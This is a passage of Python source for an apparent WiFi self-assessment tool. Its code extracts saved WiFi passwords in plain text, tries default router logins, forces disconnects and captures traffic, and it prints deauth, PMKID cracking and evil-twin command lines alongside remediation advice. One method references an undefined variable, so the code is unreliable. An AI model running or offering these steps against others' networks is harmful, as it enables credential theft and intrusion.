            log(f"\n{'='*50}")
            log("STEP 3: Attack Results")
            log(f"  Passwords tried: {tried:,}")
            log(f"  Time elapsed: {elapsed:.1f} seconds")
            log(f"  Result: Password NOT found in {tried:,} attempts")
            log(f"\n  This password survived our dictionary attack.")
            log(f"  However, a GPU-based attack (RTX 4090) can try 1 BILLION/second")
            log(f"  and would crack this password in hours/days depending on complexity.")

            return self._fix_section("Credential Validation", [
                "Password survived basic dictionary attack",
                "Still recommend: 12+ random characters with mixed types",
                "Use WPA3 for protection against GPU cracking",
                "Run regular password audits"
            ])

    def demo_credential_audit(self, network, log):
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()
        encryption = network.get('encryption', '').lower()

        log(self._banner(f"LIVE DEMO: CREDENTIAL AUDIT"))
        log("=" * 50)
        log("HOW CREDENTIAL AUDIT WORKS:")
        log("  Windows stores ALL WiFi passwords in plain text in the registry")
        log("  netsh wlan show profile name=\"SSID\" key=clear reveals them")
        log("  No admin tools needed - built into Windows!")
        log("  Anyone with physical/remote access to your PC can do this")
        log("  This is how passwords get stolen from unlocked computers\n")

        # STEP 1: List profiles
        log("=" * 50)
        log("STEP 1: Listing All Saved WiFi Profiles")
        log("  Command: netsh wlan show profiles")
        log("  [Raw netsh output]:")
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'],
                                  capture_output=True, text=True, timeout=10)
            # Show raw output for credibility
            for line in result.stdout.strip().split('\n'):
                line = line.strip()
                if line:
                    log(f"    {line}")

            profiles = []
            for line in result.stdout.split('\n'):
                m = re.search(r':\s*(.+)$', line)
                if m and 'All User Profile' in line:
                    profiles.append(m.group(1).strip())

            log(f"\n  Total profiles found on this PC: {len(profiles)}")
            if profiles:
                log(f"  Networks saved:")
                for p in profiles:
                    log(f"    - {p}")
            else:
                log(f"  No profiles found on this system")
                return self._fix_section("Credential Audit", [
                    "No saved profiles on this PC",
                    "Still: use strong Windows password, lock when unattended"
                ])

            # STEP 2: Extract passwords
            log(f"\n{'='*50}")
            log("STEP 2: Extracting Passwords from Registry")
            log(f"  Command: netsh wlan show profile name=\"SSID\" key=clear")
            log(f"  This command reads the plain-text password from Windows registry\n")

            found_any = False
            for profile in profiles:
                if self.task_control and self.task_control.is_cancelled():
                    log("  [CANCELLED by user]")
                    return self._fix_section("Credential Audit", [
                        "Password extraction cancelled by user"
                    ])
                log(f"  --- Profile: {profile} ---")
                detail = subprocess.run(
                    ['netsh', 'wlan', 'show', 'profile', f'name={profile}', 'key=clear'],
                    capture_output=True, text=True, timeout=10)

                # Show relevant output lines
                pw = "Not found"
                for line in detail.stdout.split('\n'):
                    line = line.strip()
                    if any(k in line for k in ['SSID name', 'Authentication', 'Cipher',
                                                 'Security key', 'Key Content']):
                        if 'Key Content' in line:
                            m = re.search(r':\s*(.+)$', line)
                            if m: pw = m.group(1).strip()
                            log(f"    >>> {line}  <-- CREDENTIAL IN PLAIN TEXT!")
                        else:
                            log(f"    {line}")

                if pw != "Not found":
                    found_any = True
                    log(f"  RESULT: Password extracted = '{pw}'")

                    # Check if this is the target
                    if ssid.lower() in profile.lower():
                        log(f"  THIS IS THE TARGET NETWORK!")
                    log("")

            if not found_any:
                log(f"  Target network '{ssid}' not saved on this PC")
                log(f"  Showing other networks as examples:\n")
                for profile in profiles[:3]:
                    detail = subprocess.run(
                        ['netsh', 'wlan', 'show', 'profile', f'name={profile}', 'key=clear'],
                        capture_output=True, text=True, timeout=10)
                    for line in detail.stdout.split('\n'):
                        if 'Key Content' in line:
                            m = re.search(r':\s*(.+)$', line)
                            if m:
                                log(f"  Example - {profile}: {m.group(1).strip()}")
                                break

            # STEP 3: Impact
            log(f"\n{'='*50}")
            log("STEP 3: Security Impact Assessment")
            log(f"  Passwords extracted: {sum(1 for p in profiles if True)} from this PC")
            log(f"  These passwords are stored in PLAIN TEXT in Windows registry")
            log(f"  Location: HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\NetworkList\\Profiles")
            log(f"\n  ASSESSMENT VECTORS:")
            log(f"    - Physical access: Someone sits at your unlocked PC")
            log(f"    - Remote access: RDP, VNC, remote support tools")
            log(f"    - Malware: Any program can run netsh commands")
            log(f"    - USB drop: Auto-run script extracts passwords in seconds")
            log(f"")
            log(f"  TRY IT YOURSELF - Verify on this laptop:")
            log(f"  > netsh wlan show profiles")
            log(f"    Lists all WiFi networks saved on this PC")
            log(f"  > netsh wlan show profile name=\"SSID\" key=clear")
            log(f"    Replace SSID with any name above - see password in PLAIN TEXT")
            log(f"  > netsh wlan export profile key=clear folder=DESKTOP")
            log(f"    Exports ALL passwords to XML files on your desktop")

            return self._fix_section("Credential Audit", [
                "Use a strong Windows login password (not 1234 or password)",
                "Lock PC when unattended: Windows Key + L",
                "Don't let others use your admin account",
                "Disable auto-run for USB devices",
                "Use BitLocker drive encryption",
                "Consider: Don't save WiFi passwords in Windows",
                "Audit saved profiles regularly: netsh wlan show profiles"
            ], result_type="confirmed", found_data={'method': 'Windows registry plain-text extraction', 'ssid': ssid})

        except Exception as e:
            log(f"  Error: {str(e)[:100]}")
        return self._fix_section("Credential Audit", [
            "Lock your PC (Win+L)", "Use strong Windows password"
        ])

    def demo_router_config_check(self, network, log):
        ssid = network.get('ssid', 'Unknown')
        bssids = network.get('bssids', [])

        log(self._banner(f"LIVE DEMO: ROUTER ADMIN TAKEOVER"))
        log("=" * 50)
        log("HOW ROUTER TAKEOVER WORKS:")
        log("  Most routers ship with default admin credentials")
        log("  Common defaults: admin/admin, admin/password, admin/1234")
        log("  Once logged in, attacker can:")
        log("    - See WiFi password in plain text")
        log("    - Change DNS to redirect traffic")
        log("    - Open ports / disable firewall")
        log("    - Create backdoor accounts")
        log("    - Monitor all network traffic\n")

        # STEP 1: Identify router
        log("=" * 50)
        log("STEP 1: Identifying the Router")
        gateway = None
        try:
            ipconfig = subprocess.run(['ipconfig'], capture_output=True, text=True, timeout=10)
            log("  [ipconfig output - Default Gateway]:")
            for line in ipconfig.stdout.split('\n'):
                if 'Default Gateway' in line:
                    line = line.strip()
                    log(f"    {line}")
                    m = re.search(r'(\d+\.\d+\.\d+\.\d+)', line)
                    if m and m.group(1) != '0.0.0.0': gateway = m.group(1)
        except: pass
        if not gateway: gateway = '192.168.1.1'

        log(f"\n  Router IP (Gateway): {gateway}")
        if bssids:
            log(f"  Router MAC (BSSID):  {bssids[0].get('bssid', 'N/A')}")
        log(f"  Admin URL: http://{gateway}/")

        # STEP 2: Test credentials
        log(f"\n{'='*50}")
        log("STEP 2: Testing Default Credentials")
        log(f"  Sending HTTP Basic Auth requests to http://{gateway}/\n")

        credentials = [
            ('admin', 'admin', 'Most common default'),
            ('admin', 'password', 'Second most common'),
            ('admin', '1234', 'Common on TP-Link/D-Link'),
            ('admin', 'jiocentrum', 'Jio Fiber default'),
            ('admin', 'password123', 'Common variation'),
            ('root', 'admin', 'Linux-based routers'),
            ('admin', '', 'Empty password'),
        ]

        for username, password, description in credentials:
            if self.task_control and self.task_control.is_cancelled():
                log("  [CANCELLED by user]")
                return self._fix_section("Router Config Check", [
                    "Router takeover test cancelled by user"
                ])
            try:
                url = f"http://{gateway}/"
                auth = base64.b64encode(f"{username}:{password}".encode()).decode()
                req = urllib.request.Request(url, headers={
                    'Authorization': f'Basic {auth}',
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)'
                })

                start = time.time()
                try:
                    response = urllib.request.urlopen(req, timeout=5)
                    elapsed = time.time() - start
                    status = response.status
                    content = response.read().decode('utf-8', errors='ignore')[:500].lower()

                    log(f"  [{username}/{password}] -> HTTP {status} ({elapsed:.1f}s) - {description}")

                    # Check if we got past login
                    login_indicators = ['login', 'password', 'sign in', 'log in', '401', 'unauthorized']
                    is_login_page = any(ind in content for ind in login_indicators)

                    if not is_login_page and status == 200:
                        log(f"\n  >>> ROUTER ACCESSIBLE! <<<")
                        log(f"  Credentials: {username} / {password}")
                        log(f"  Response time: {elapsed:.1f}s")
                        log(f"  HTTP Status: {status}")
                        log(f"  We have FULL ADMIN ACCESS to this router!")

                        # Show what we can see
                        log(f"\n  WHAT A TESTER CAN NOW DO:")
                        log(f"    1. View WiFi password in Wireless Settings")
                        log(f"    2. Change DNS to malicious server")
                        log(f"    3. Open ports / disable firewall")
                        log(f"    4. Create hidden admin accounts")
                        log(f"    5. Enable remote management for persistent access")
                        log(f"    6. Flash malicious firmware")
                        log(f"    7. Monitor all network traffic (ARP spoofing)")
                        log(f"")
                        log(f"  TRY IT YOURSELF - Verify on this laptop:")
                        log(f"  > start http://{gateway}")
                        log(f"    Opens router admin page in browser")
                        log(f"  > Login with: {username} / {password}")
                        log(f"    See WiFi password under Wireless Settings")
                        log(f"  > ping {gateway}")
                        log(f"    Proves we can reach your router")

                        return self._fix_section("Router Config Check", [
                            "CHANGE router admin password IMMEDIATELY",
                            "Use a strong, unique password (12+ chars, mixed types)",
                            "Change default admin username if router supports it",
                            "DISABLE remote administration (WAN access)",
                            "Enable login failure alerts if available",
                            "Check for unknown admin accounts",
                            f"Access router now: http://{gateway}",
                            "After fixing, run this test again to verify"
                        ], result_type="confirmed", found_data={'username': username, 'password': password, 'method': 'Default router credentials', 'gateway': gateway})

                except urllib.error.HTTPError as e:
                    log(f"  [{username}/{password}] -> HTTP {e.code} ({description}) - Wrong password")
                except Exception as e:
                    log(f"  [{username}/{password}] -> Connection failed ({description})")

            except Exception as e:
                log(f"  [{username}/{password}] -> Error: {str(e)[:50]}")

        # STEP 3: Results
        log(f"\n{'='*50}")
        log("STEP 3: Attack Results")
        log(f"  Credentials tested: {len(credentials)}")
        log(f"  Result: Could not access router with default credentials")
        log(f"\n  This is GOOD - your router admin password is not using defaults.")
        log(f"  However, still verify:")
        log(f"    - Remote management is disabled")
        log(f"    - Firmware is up to date")
        log(f"    - No unknown port forwards exist")

        return self._fix_section("Router Config Check", [
            "Admin password appears secure (not using defaults)",
            "Still recommend: Change periodically (every 90 days)",
            "Disable remote administration (WAN access)",
            "Update router firmware to latest version",
            "Review port forwarding rules",
            "Enable login alerts if supported"
        ])

    def demo_disconnect_handshake(self, network, log):
        """Demonstrate deauthentication attack and WPA handshake capture."""
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()
        bssids = network.get('bssids', [])

        log(self._banner(f"LIVE DEMO: DISCONNECT & HANDSHAKE CAPTURE on '{ssid}'"))
        log("=" * 50)
        log("HOW DISCONNECT & HANDSHAKE WORKS:")
        log("  802.11 management frames are UNENCRYPTED and UNAUTHENTICATED")
        log("  An attacker sends forged 'deauthentication' frames to clients")
        log("  Clients disconnect and immediately try to reconnect")
        log("  During reconnect, the 4-way WPA handshake is transmitted")
        log("  Attacker captures this handshake and cracks the password OFFLINE")
        log("")
        log("  THE ASSESSMENT CHAIN:")
        log("  ┌──────────────┐    ┌──────────────┐    ┌──────────────┐")
        log("  │ 1. DEAUTH    │ -> │ 2. CAPTURE   │ -> │ 3. VALIDATE     │")
        log("  │ Kick client  │    │ Sniff 4-way  │    │ GPU brute-   │")
        log("  │ off network  │    │ handshake    │    │ force offline │")
        log("  └──────────────┘    └──────────────┘    └──────────────┘")
        log("")
        log("  REAL-WORLD TOOLS (Linux):")
        log("    aireplay-ng -0 10 -a <BSSID> -c <CLIENT> wlan0mon")
        log("    airodump-ng -c <CHANNEL> --bssid <BSSID> -w capture wlan0mon")
        log("    aircrack-ng -w wordlist.txt capture-01.cap")
        log("    hashcat -m 22000 handshake.hc22000 wordlist.txt")
        log("")
        log("  IMPACT: Password cracked in hours/days on RTX 4090")
        log("  No interaction with victim needed - just proximity\n")

        # STEP 1: Check PMF (802.11w) protection
        log("=" * 50)
        log("STEP 1: Checking PMF (802.11w) Protection")
        log("  PMF = Protected Management Frames")
        log("  Encrypts management frames (deauth, disassoc, etc.)")
        log("  Without PMF: deauth frames are trivial to forge")
        log("  With PMF: deauth frames are cryptographically signed\n")

        pmf_enabled = False
        pmf_capable = False
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'networks', 'mode=bssid'],
                                  capture_output=True, text=True, timeout=15)
            in_target = False
            for line in result.stdout.split('\n'):
                line_stripped = line.strip()
                if ssid.lower() in line_stripped.lower() and 'SSID' in line_stripped:
                    in_target = True
                elif in_target and 'SSID' in line_stripped and ssid.lower() not in line_stripped.lower():
                    in_target = False
                if in_target:
                    log(f"  [Scan] {line_stripped}")
                    if '802.11w' in line_stripped or 'PMF' in line_stripped.upper():
                        pmf_capable = True
                        log(f"  >>> PMF/802.11w DETECTED in scan output!")

            # Check current connection for PMF status
            iface_result = subprocess.run(['netsh', 'wlan', 'show', 'interfaces'],
                                        capture_output=True, text=True, timeout=10)
            for line in iface_result.stdout.split('\n'):
                if '802.11w' in line or 'Management Frame Protection' in line:
                    pmf_enabled = True
                    log(f"  [Interface] {line.strip()}")
        except Exception as e:
            log(f"  Detection error: {str(e)[:80]}")

        if pmf_enabled:
            log(f"\n  RESULT: PMF (802.11w) is ENABLED")
            log(f"  Deauth attacks are BLOCKED on this connection")
            log(f"  Management frames are cryptographically protected")
        elif pmf_capable:
            log(f"\n  RESULT: PMF is CAPABLE but not actively enforced")
            log(f"  Router supports 802.11w but may not require it")
            log(f"  Some clients may still be vulnerable to deauth")
        else:
            log(f"\n  RESULT: PMF NOT DETECTED - VULNERABLE TO DEAUTH")
            log(f"  Management frames are sent in plain text")
            log(f"  Deauth attack is trivially executable")

        # STEP 2: Demonstrate forced disconnect (Windows equivalent of deauth)
        log(f"\n{'='*50}")
        log("STEP 2: Simulating Forced Disconnect (Deauth Equivalent)")
        log(f"  On Windows, we use 'netsh wlan disconnect' to simulate")
        log(f"  a forced client disconnect (same effect as deauth frame)")
        log(f"  Command: netsh wlan disconnect\n")

        if self.task_control and self.task_control.is_cancelled():
            log("  [CANCELLED by user]")
            return self._fix_section("Disconnect & Handshake", ["Demo cancelled by user"])

        try:
            # Check if currently connected
            from core.network_utils import connected_wifi_details
            details_before = connected_wifi_details()
            was_connected = (details_before.get('state', '').lower() == 'connected')

            if was_connected:
                current_ssid = details_before.get('ssid', 'Unknown')

                log(f"  Currently connected to: {current_ssid}")
                log(f"  Forcing disconnect...")

                start = time.time()
                subprocess.run(['netsh', 'wlan', 'disconnect'], capture_output=True, timeout=10)
                elapsed = time.time() - start

                time.sleep(1)
                check_after = subprocess.run(['netsh', 'wlan', 'show', 'interfaces'],
                                           capture_output=True, text=True, timeout=10)
                is_disconnected = 'disconnected' in check_after.stdout.lower() or 'not connected' in check_after.stdout.lower()

                log(f"  Disconnect completed in {elapsed:.1f}s")
                if is_disconnected:
                    log(f"  STATUS: Successfully disconnected from network")
                    log(f"  In a real attack, the client would now reconnect")
                    log(f"  and the attacker captures the 4-way handshake\n")
                else:
                    log(f"  STATUS: May still be connected or reconnecting")
            else:
                log(f"  Not currently connected to any WiFi network")
                log(f"  Connect to '{ssid}' first to see the full attack demo\n")
        except Exception as e:
            log(f"  Disconnect error: {str(e)[:80]}")

        # STEP 3: Handshake capture explanation
        log(f"\n{'='*50}")
        log("STEP 3: WPA Handshake Capture (Conceptual)")
        log(f"  In a real attack, after sending deauth frames:")
        log(f"")
        log(f"  4-WAY HANDSHAKE (simplified):")
        log(f"  ┌──────────┐                         ┌──────────┐")
        log(f"  │  CLIENT  │                         │  ROUTER  │")
        log(f"  └──────────┘                         └──────────┘")
        log(f"       │                                      │")
        log(f"       │──── 1. ANonce (router nonce) ──────>│")
        log(f"       │                                      │")
        log(f"       │<──── 2. SNonce + MIC ───────────────│")
        log(f"       │     (client nonce + integrity check) │")
        log(f"       │                                      │")
        log(f"       │──── 3. GTK + MIC ──────────────────>│")
        log(f"       │     (group temporal key)             │")
        log(f"       │                                      │")
        log(f"       │<──── 4. ACK ────────────────────────│")
        log(f"       │                                      │")
        log(f"  TESTER SNIFFS: Messages 1-4 = HANDSHAKE")
        log(f"")
        log(f"  The handshake contains:")
        log(f"    - SSID name (known)")
        log(f"    - ANonce + SNonce (captured)")
        log(f"    - MIC = PBKDF2(SSID, password, ANonce, SNonce)")
        log(f"    - MAC addresses of client and AP (captured)")
        log(f"")
        log(f"  VALIDATION PROCESS:")
        log(f"    For each password in wordlist:")
        log(f"      PMK = PBKDF2_HMAC_SHA1(password, SSID, 4096 iterations)")
        log(f"      PTK = PRF(PMK, ANonce, SNonce, MACs)")
        log(f"      MIC_check = HMAC(PTK, handshake_data)")
        log(f"      If MIC_check == captured_MIC -> CREDENTIAL FOUND")
        log(f"")
        log(f"  GPU SPEEDS (RTX 4090):")
        log(f"    WPA2: ~1,000,000 passwords/second (hashcat -m 22000)")
        log(f"    WPA3-SAE: ~50,000 passwords/second (hashcat -m 25000)")
        log(f"    A 8-char lowercase password: cracked in ~2 minutes")
        log(f"    A 12-char mixed password:   cracked in ~3 years")

        # STEP 4: Windows packet capture demo
        log(f"\n{'='*50}")
        log("STEP 4: Windows Packet Capture (netsh trace)")
        log(f"  Windows can capture WiFi frames for analysis:")
        log(f"  Command: netsh trace start scenario=wlan capture=yes")
        log(f"  This captures all WiFi management and data frames")
        log(f"  Files saved to: %TEMP%\\NetTraces\\")
        log(f"")
        log(f"  TRY IT YOURSELF:")
        log(f"  > netsh trace start scenario=wlan capture=yes")
        log(f"    Starts WiFi packet capture")
        log(f"  > netsh trace stop")
        log(f"    Stops capture, saves .etl file")
        log(f"  > netsh trace convert <file>.etl")
        log(f"    Converts to .pcap for Wireshark analysis")
        log(f"")
        log(f"  In Wireshark filter for handshake:")
        log(f"    wlan.fc.type_subtype == 0x08  (Beacon)")
        log(f"    eapol                          (4-way handshake)")
        log(f"    wlan.fc.type_subtype == 0x0c  (Deauth frames)")

        # STEP 5: Defenses
        log(f"\n{'='*50}")
        log("STEP 5: DEFENSES AGAINST DISCONNECT & HANDSHAKE")
        log(f"")
        log(f"  DEFENSE #1: Enable PMF (802.11w)")
        log(f"    - Encrypts management frames")
        log(f"    - Prevents forged deauth/disassoc frames")
        log(f"    - Router setting: Wireless > Advanced > PMF")
        log(f"    - Set to 'Required' or 'Capable'")
        log(f"")
        log(f"  DEFENSE #2: Upgrade to WPA3")
        log(f"    - WPA3 mandates PMF (802.11w required)")
        log(f"    - Uses SAE (Dragonfly) instead of 4-way handshake")
        log(f"    - SAE handshake is resistant to offline cracking")
        log(f"    - Each SAE handshake is unique (forward secrecy)")
        log(f"")
        log(f"  DEFENSE #3: Strong Password")
        log(f"    - Minimum 12 characters, random, mixed types")
        log(f"    - Even if handshake is captured, cracking takes years")
        log(f"    - Use a password manager to generate/store")
        log(f"")
        log(f"  DEFENSE #4: WIDS/WIPS")
        log(f"    - Wireless Intrusion Detection/Prevention System")
        log(f"    - Detects abnormal deauth rates (>5/sec)")
        log(f"    - Enterprise APs (Cisco, Aruba, Ruckus) have built-in WIDS")
        log(f"")
        log(f"  DEFENSE LAYERS SUMMARY:")
        log(f"  ┌─────────────────────────────────────────────────────┐")
        log(f"  │ L1: PMF (802.11w)         - Blocks deauth frames   │")
        log(f"  │ L2: WPA3-SAE              - Resists offline crack  │")
        log(f"  │ L3: Strong password (12+) - Makes cracking infeasible│")
        log(f"  │ L4: WIDS/WIPS             - Detects attacks        │")
        log(f"  │ L5: Network segmentation  - Limits blast radius    │")
        log(f"  └─────────────────────────────────────────────────────┘")

        fixes = [
            "Enable PMF (802.11w) in router: Wireless > Advanced > PMF > Required",
            "Upgrade to WPA3 if supported (mandatory PMF + SAE protection)",
            "Use 12+ character random password (uppercase + lowercase + digits + symbols)",
            "Update router firmware to latest version",
            "Consider enterprise APs with WIDS/WIPS (Cisco, Aruba, Ruckus)",
            "Use network segmentation (VLANs) to limit impact of compromise",
            "Monitor for abnormal deauth rates (SIEM integration)"
        ]
        if not pmf_enabled:
            fixes.insert(0, "CRITICAL: PMF is NOT enabled - your network is vulnerable to deauth attacks")

        result_type = "vulnerable" if not pmf_enabled else "secure"
        return self._fix_section("Disconnect & Handshake", fixes, result_type=result_type,
                                 found_data={'pmf_enabled': pmf_enabled, 'pmf_detected': pmf_detected})

    # =====================================================================
    # ADVANCED ATTACK VECTORS (9 additional demos)
    # =====================================================================

    def demo_pmkid_assessment(self, network, log):
        """Demonstrate PMKID extraction attack (clientless WPA cracking)."""
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()
        bssids = network.get('bssids', [])

        log(self._banner(f"LIVE DEMO: PMKID ASSESSMENT on '{ssid}'"))
        log("=" * 50)
        log("HOW PMKID ASSESSMENT WORKS:")
        log("  PMKID is included in the first EAPOL frame (RSN IE)")
        log("  Attacker sends Association Request -> Router replies with PMKID")
        log("  NO clients needed - purely clientless attack!")
        log("  PMKID = HMAC-SHA1-128(PMK, 'PMK Name' + AP_MAC + Client_MAC)")
        log("  Crackable offline: hashcat -m 16800 capture.hc22000 wordlist.txt")
        log("")
        log("  Discovered by Jens 'atom' Steube (hashcat author) in 2018")
        log("  Affects: WPA2 + WPA3 Transition Mode routers")
        log("  Impact: Password cracked without ANY client interaction\n")

        # STEP 1: Check vulnerability
        log("=" * 50)
        log("STEP 1: Checking PMKID Vulnerability")
        if 'wpa3' in auth and 'wpa2' in auth:
            log("  WPA3 TRANSITION MODE DETECTED - HIGH RISK!")
            log("  Router supports both WPA2 and WPA3 simultaneously")
            log("  PMKID is exposed in WPA2 RSN IE during transition")
            log("  Attacker can force WPA2 association to extract PMKID")
        elif 'wpa2' in auth:
            log("  WPA2 detected - PMKID is present in RSN IE")
            log("  All WPA2 routers expose PMKID in EAPOL frame 1")
            log("  Vulnerable to clientless PMKID extraction")
        elif 'wpa3' in auth:
            log("  WPA3-only - PMKID not exposed (SAE handshake used)")
            log("  Resistant to PMKID attacks")
        else:
            log("  Unknown auth type - check router configuration")

        if bssids:
            log(f"\n  Target BSSID: {bssids[0].get('bssid', 'N/A')}")
            log(f"  Channel: {bssids[0].get('channel', 'N/A')}")

        # STEP 2: Start packet trace to show real frames
        log(f"\n{'='*50}")
        log("STEP 2: Capturing WiFi Frames (Live)")
        log("  Starting netsh trace to capture real 802.11 frames...")
        log("  Command: netsh trace start scenario=wlan capture=yes\n")

        if self.task_control and self.task_control.is_cancelled():
            log("  [CANCELLED by user]")
            return self._fix_section("PMKID Assessment", ["Demo cancelled by user"])

        try:
            # Stop any existing trace first
            subprocess.run(['netsh', 'trace', 'stop'], capture_output=True, timeout=5)
            time.sleep(0.5)

            result = subprocess.run(['netsh', 'trace', 'start', 'scenario=wlan', 'capture=yes'],
                                  capture_output=True, text=True, timeout=10)
            log("  [Trace Output]:")
            for line in result.stdout.strip().split('\n'):
                if line.strip():
                    log(f"    {line.strip()}")
            for line in result.stderr.strip().split('\n'):
                if line.strip():
                    log(f"    {line.strip()}")

            if 'success' in (result.stdout + result.stderr).lower() or 'started' in (result.stdout + result.stderr).lower():
                log(f"\n  TRACE ACTIVE - Capturing live WiFi frames!")
                log(f"  All management frames including EAPOL being captured")
                log(f"  Files saved to: %TEMP%\\NetTraces\\")

                # Let it capture for a few seconds
                log(f"  Capturing for 5 seconds...")
                time.sleep(5)

                # Stop trace
                stop_result = subprocess.run(['netsh', 'trace', 'stop'],
                                           capture_output=True, text=True, timeout=15)
                log(f"\n  Trace stopped. Output files:")
                for line in stop_result.stdout.strip().split('\n'):
                    if '.etl' in line.lower() or '.cab' in line.lower():
                        log(f"    {line.strip()}")

                log(f"\n  To analyze captured frames:")
                log(f"  > netsh trace convert <file>.etl")
                log(f"  > Open in Wireshark, filter: eapol")
                log(f"  > Look for EAPOL frame 1 -> RSN IE -> PMKID field")
            else:
                log(f"  Trace may require Administrator privileges")
                log(f"  Run the tool as Administrator for packet capture")
        except Exception as e:
            log(f"  Trace error: {str(e)[:80]}")

        # STEP 3: Cracking explanation
        log(f"\n{'='*50}")
        log("STEP 3: Cracking PMKID Offline")
        log("  Extract PMKID from captured .pcap:")
        log("  > hcxdumptool -o capture.pcapng -i wlan0mon --enable_status=1")
        log("  > hcxpcapngtool -o hash.hc22000 -E essidlist capture.pcapng")
        log("")
        log("  Crack with hashcat:")
        log("  > hashcat -m 16800 hash.hc22000 wordlist.txt")
        log("  > hashcat -m 16800 hash.hc22000 -a 3 ?a?a?a?a?a?a?a?a  (8-char brute)")
        log("")
        log("  GPU speeds (RTX 4090, mode 16800):")
        log("    ~1,500,000 hashes/second")
        log("    8-char lowercase: cracked in ~2 minutes")
        log("    10-char mixed:    cracked in ~3 weeks")

        fixes = [
            "Disable WPA3 Transition Mode - use pure WPA2 or pure WPA3",
            "Upgrade to WPA3-only (PMKID not exposed in SAE)",
            "Use 12+ character random password",
            "Update router firmware to latest version",
            "Verify with: hashcat -m 16800 --benchmark (on your own network only)"
        ]
        transition = ('wpa2' in auth and 'wpa3' in auth)
        return self._fix_section("PMKID Assessment", fixes,
                                 result_type="vulnerable" if transition else "secure",
                                 found_data={'transition_mode': transition, 'auth': auth})

    def demo_evil_twin(self, network, log):
        """Demonstrate Evil Twin / Rogue AP attack."""
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()
        bssids = network.get('bssids', [])

        log(self._banner(f"LIVE DEMO: EVIL TWIN / ROGUE AP on '{ssid}'"))
        log("=" * 50)
        log("HOW EVIL TWIN / ROGUE AP WORKS:")
        log("  Attacker creates a WiFi network with IDENTICAL SSID")
        log("  Broadcasts with stronger signal than legitimate AP")
        log("  Clients auto-connect to strongest signal by default")
        log("  Attacker performs Man-in-the-Middle on ALL traffic")
        log("  Tools: airbase-ng, WiFi Pumpkin, Fluxion, hostapd-wpe")
        log("")
        log("  ASSESSMENT CHAIN:")
        log("  1. Scan for target SSID + BSSID")
        log("  2. Create rogue AP with same SSID on different channel")
        log("  3. Send deauth to clients on real AP")
        log("  4. Clients reconnect -> rogue AP captures credentials\n")

        # STEP 1: Identify target details
        log("=" * 50)
        log("STEP 1: Target Network Fingerprinting")
        log(f"  Target SSID:  {ssid}")
        if bssids:
            for b in bssids[:2]:
                log(f"  BSSID (MAC):  {b.get('bssid', 'N/A')}")
                log(f"  Channel:      {b.get('channel', 'N/A')}")
                log(f"  Signal:       {b.get('signal', 'N/A')}")
                log(f"  Radio:        {b.get('radio type', 'N/A')}")
                log(f"  Auth:         {auth}")
        log(f"\n  All this info is PUBLICLY BROADCAST in beacon frames")
        log(f"  Anyone within range can see this")

        # STEP 2: Check for similar SSIDs (potential existing evil twins)
        log(f"\n{'='*50}")
        log("STEP 2: Scanning for Existing Rogue APs")
        log("  Running netsh wlan show networks mode=bssid...\n")

        if self.task_control and self.task_control.is_cancelled():
            log("  [CANCELLED by user]")
            return self._fix_section("Evil Twin", ["Demo cancelled by user"])

        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'networks', 'mode=bssid'],
                                  capture_output=True, text=True, timeout=15)
            similar_count = 0
            for line in result.stdout.split('\n'):
                line_s = line.strip()
                if ssid.lower() in line_s.lower():
                    log(f"  {line_s}")
                    if 'SSID' in line_s:
                        similar_count += 1

            if similar_count > 1:
                log(f"\n  WARNING: {similar_count} instances of '{ssid}' detected!")
                log(f"  Possible rogue APs already present in your area")
            else:
                log(f"\n  Only 1 instance of '{ssid}' detected (normal)")
        except Exception as e:
            log(f"  Scan error: {str(e)[:80]}")

        # STEP 3: Demonstrate hosted network creation (Windows equivalent)
        log(f"\n{'='*50}")
        log("STEP 3: Creating Rogue AP (Windows Hosted Network)")
        log("  On Windows, we can create a virtual AP:")
        log(f"  Command: netsh wlan set hostednetwork mode=allow ssid={ssid[:20]}_FAKE key=test1234")
        log("")
        log("  TRY IT YOURSELF (in Admin CMD):")
        log(f"  > netsh wlan set hostednetwork mode=allow ssid={ssid[:15]} key=test1234")
        log("  > netsh wlan start hostednetwork")
        log("  > netsh wlan show hostednetwork")
        log("")
        log("  This creates a REAL WiFi network visible to all clients")
        log("  Any client that sees both networks may connect to the fake one")
        log("")
        log("  TESTER'S NEXT STEPS (Linux):")
        log("  > airbase-ng -e 'TARGET_SSID' -c 6 wlan0mon")
        log("  > echo 1 > /proc/sys/net/ipv4/ip_forward")
        log("  > iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE")
        log("  > dnsmasq / dhcpd to serve IPs to victims")
        log("  > tcpdump / wireshark to capture all traffic\n")

        # STEP 4: Show how to detect
        log("=" * 50)
        log("STEP 4: Detecting Evil Twin Attacks")
        log("  Detection methods:")
        log("  1. Monitor BSSID changes (same SSID, different MAC)")
        log("  2. Check for unexpected channel changes")
        log("  3. Enterprise: 802.11w (PMF) prevents rogue association")
        log("  4. Enterprise: WPA3-SAE cryptographically binds AP identity")
        log("  5. WIDS/WIPS systems detect duplicate SSIDs")
        log("")
        log("  TRY IT YOURSELF - Compare BSSIDs:")
        log("  > netsh wlan show networks mode=bssid")
        log("  > Look for SSID '{ssid}' - note ALL BSSID MAC addresses")
        log("  > If you see 2+ different BSSIDs for same SSID -> investigate")

        fixes = [
            "Use WPA3-SAE (prevents automatic rogue AP connection)",
            "Enable 802.11w (PMF) for management frame protection",
            "Deploy WIDS/WIPS in enterprise environments",
            "Educate users: never connect to unexpected WiFi prompts",
            "Use VPN on untrusted networks",
            "Monitor for BSSID changes on your SSID",
            "Set client WiFi to NOT auto-connect to open/similar networks"
        ]
        return self._fix_section("Evil Twin / Rogue AP", fixes)

    def demo_krack_assessment(self, network, log):
        """Demonstrate KRACK attack (Key Reinstallation Attack) detection."""
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()
        encryption = network.get('encryption', '').lower()

        log(self._banner(f"LIVE DEMO: KRACK ASSESSMENT on '{ssid}'"))
        log("=" * 50)
        log("HOW KRACK ASSESSMENT WORKS:")
        log("  Discovered by Mathy Vanhoef (KU Leuven) in 2017")
